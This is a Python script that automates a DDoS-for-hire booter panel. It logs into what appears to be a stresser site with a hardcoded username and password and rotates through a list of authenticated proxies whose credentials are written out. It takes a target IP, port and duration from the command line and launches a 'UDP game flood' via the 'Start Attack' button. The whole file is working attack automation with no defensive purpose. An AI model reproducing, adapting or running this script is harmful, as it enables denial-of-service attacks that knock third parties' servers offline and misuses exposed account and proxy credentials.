import sys
import random
import time
from playwright.sync_api import sync_playwright

# ========== YOUR CREDENTIALS (use a real, existing account) ==========
USERNAME = "Safe80"
PASSWORD = "React@1000"
PACKET_SIZE = "1400"
METHOD = "UDP game flood"
CONCURRENTS = "1"

LOGIN_URL = "https://etherstress.su/login"

# Proxy list (optional – remove or keep as is)
PROXY_LIST = [
    "142.111.48.253:7030:jqjybxga:0x9qfg197gez",
    "23.95.150.145:6114:jqjybxga:0x9qfg197gez",
    "45.38.107.97:6014:jqjybxga:0x9qfg197gez",
    "198.23.243.226:6361:jqjybxga:0x9qfg197gez",
    "84.247.60.125:6095:jqjybxga:0x9qfg197gez",
    "104.239.107.47:5699:jqjybxga:0x9qfg197gez",
    "23.27.208.120:5830:jqjybxga:0x9qfg197gez",
    "23.229.19.94:8689:jqjybxga:0x9qfg197gez",
    "2.57.20.2:6983:jqjybxga:0x9qfg197gez",
    "198.154.89.151:6242:jqjybxga:0x9qfg197gez",
]

def get_random_proxy():
    proxy_str = random.choice(PROXY_LIST)
    ip, port, user, pwd = proxy_str.split(":")
    return {"server": f"http://{ip}:{port}", "username": user, "password": pwd}

if len(sys.argv) != 4:
    print("Usage: python bot.py <TARGET_IP> <TARGET_PORT> <DURATION>")
    print("Example: python bot.py 20.235.92.205 12544 120")
    sys.exit(1)

TARGET_IP = sys.argv[1]
TARGET_PORT = sys.argv[2]
DURATION = sys.argv[3]

# Retry with different proxies
for attempt in range(min(3, len(PROXY_LIST))):
    proxy = get_random_proxy()
    print(f"[Attempt {attempt+1}] Using proxy {proxy['server']}")
    try:
        with sync_playwright() as p:
            browser = p.chromium.launch(headless=False, proxy=proxy)
            page = browser.new_page()
            page.set_default_timeout(15000)

            # Login
            page.goto(LOGIN_URL)
            page.fill('input[type="text"]', USERNAME)
            page.fill('input[type="password"]', PASSWORD)
            page.click('button:has-text("Sign in")')
            page.wait_for_timeout(4000)

            # Go to Panel
            page.click('a:has-text("Panel")')
            page.wait_for_timeout(3000)
            page.wait_for_selector('input[placeholder="Target"]')

            # Fill attack parameters
            page.fill('input[placeholder="Target"]', TARGET_IP)
            page.fill('input[placeholder="Port"]', TARGET_PORT)
            page.fill('input[placeholder="Size"]', PACKET_SIZE)
            page.fill('input[placeholder="Time"]', DURATION)
            page.select_option('select', label=METHOD)
            page.click(f'button:has-text("{CONCURRENTS}")')

            # Start attack
            page.click('button:has-text("Start Attack")')
            print(f"[✓] Attack sent to {TARGET_IP}:{TARGET_PORT} for {DURATION}s")
            page.wait_for_timeout(5000)
            browser.close()
            break  # success

    except Exception as e:
        print(f"[!] Proxy failed: {e}")
        continue
else:
    print("[!] All proxies exhausted. Attack failed.")
    sys.exit(1)